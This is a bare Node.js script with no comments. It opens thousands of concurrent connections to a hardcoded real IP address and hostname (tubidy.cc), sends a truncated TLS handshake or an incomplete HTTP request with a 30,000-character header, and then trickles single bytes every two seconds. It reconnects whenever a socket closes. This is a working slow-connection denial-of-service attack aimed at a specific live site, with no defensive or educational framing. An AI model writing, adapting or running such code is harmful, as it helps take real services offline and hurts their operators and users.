import net from 'node:net';
const port = Number(process.argv[2] || 443);
const conc = Number(process.argv[3] || 9000);
const host = '51.222.249.133';
const pad = 'A'.repeat(30000);
const init = Buffer.from('1603013fff01003ffb0303' + '42'.repeat(20), 'hex');
function make(i) {
  const s = net.connect({ host, port, family: 4 });
  s.setNoDelay(true);
  let t = null;
  s.on('error', () => {});
  s.on('connect', () => {
    if (port === 443) s.write(init);
    else s.write('GET /?s=' + i + '-' + Math.random() + ' HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nX-Pad: ' + pad);
    t = setInterval(() => { try { s.write(port === 443 ? 'C' : 'a'); } catch (e) {} }, 2000);
  });
  s.on('close', () => { if (t) clearInterval(t); setTimeout(() => make(i), 100); });
}
for (let i = 0; i < conc; i++) make(i);
